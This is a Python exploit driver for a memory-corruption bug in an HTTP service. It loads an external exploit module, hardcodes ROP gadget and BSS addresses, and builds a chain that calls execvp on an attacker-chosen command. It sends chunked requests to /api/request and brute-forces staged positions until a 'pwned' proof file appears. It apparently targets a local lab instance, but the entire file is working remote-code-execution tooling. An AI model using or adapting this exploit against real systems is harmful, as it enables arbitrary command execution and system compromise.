#!/usr/bin/env python3
import sys,os,time,socket,types,urllib.request
port=int(os.environ.get('PORT','3103'))
positions=[int(x,0) for x in sys.argv[1].split(',')]
cmd=(sys.argv[2] if len(sys.argv)>2 else 'touch /work/pwned').encode()
per=int(sys.argv[3]) if len(sys.argv)>3 else 30
proof=os.environ.get('PROOF','/tmp/n2sgh/pwned')
mod=types.ModuleType('ex')
exec(open('/tmp/n2sgh/eqst_exploit.py').read().replace('if __name__=="__main__": raise SystemExit(main())',''), mod.__dict__)
mod.GADGET={"mov_rax_rdi":0xeaf440,"pivot":0x228f8b8,"pop_rax":0xe81d9b,"pop_rdx":0xeebde2,"write":0xec29ee,"sub_rax_rdx":0x1495d5d,"push_rbp":0x1f8fe52,"leave":0xe3e8c6,"pop_rdi":0x1201233,"pop_rsi":0xf9522e,"execvp":0xe37d00}
mod.BSS={"bash":0x6b72800,"cc":0x6b73800,"cmd":0x6b73000,"argv":0x6b74000}
prefix=mod.build_rop_prefix(cmd+b'\0')
first=mod.build_request1(prefix)
def healthy():
    try:
        urllib.request.urlopen('http://127.0.0.1:%d/'%port,timeout=0.5).read(); return True
    except Exception: return False
def send_once(pos):
    mod.STAGED_POS=pos
    second=mod.build_request2(); hdr=mod.http_header('/api/request')
    s=socket.create_connection(('127.0.0.1',port),5)
    try:
        s.sendall(hdr+mod._chunk(first)); time.sleep(0.4)
        s.sendall(mod._chunk(second)+b'0\r\n\r\n')
    finally: s.close()
for pos in positions:
    print('TRY pos=%#x'%pos, flush=True)
    for a in range(per):
        if os.path.exists(proof): os.unlink(proof)
        # wait healthy
        for _ in range(30):
            if healthy(): break
            time.sleep(0.1)
        try: send_once(pos)
        except Exception as e:
            print(' send err',repr(e),flush=True); time.sleep(0.5); continue
        for _ in range(20):
            if os.path.exists(proof): break
            time.sleep(0.05)
        if os.path.exists(proof):
            print('PWNED pos=%#x attempt=%d'%(pos,a+1), flush=True); sys.exit(0)
        time.sleep(0.1)
    print(' ok pos=%#x'%pos, flush=True)
print('NONE', flush=True)
